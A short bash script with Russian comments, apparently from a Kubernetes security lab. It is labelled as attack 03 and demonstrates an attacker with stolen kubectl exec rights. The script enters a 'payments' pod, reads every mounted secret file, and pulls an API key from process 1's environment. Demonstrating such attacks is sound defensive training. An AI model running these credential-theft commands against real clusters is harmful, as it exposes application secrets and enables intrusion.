#!/usr/bin/env bash
# Атака 03: у атакующего есть право kubectl exec (украденный kubeconfig, лишняя роль).
# Он заходит в контейнер "прода" и забирает секреты приложения.
set -uo pipefail
NS=lab-prod; POD=payments

echo "== 1. Заходим в продовый контейнер через exec"
kubectl -n $NS exec $POD -- sh -c 'id; hostname'

echo "== 2. Читаем смонтированные секреты"
kubectl -n $NS exec $POD -- sh -c 'for f in /etc/app-secrets/*; do echo "$f: $(cat $f)"; done'

echo "== 3. Переменные окружения процесса 1 (ключ API)"
kubectl -n $NS exec $POD -- sh -c 'cat /proc/1/environ | tr "\0" "\n" | grep API_KEY'
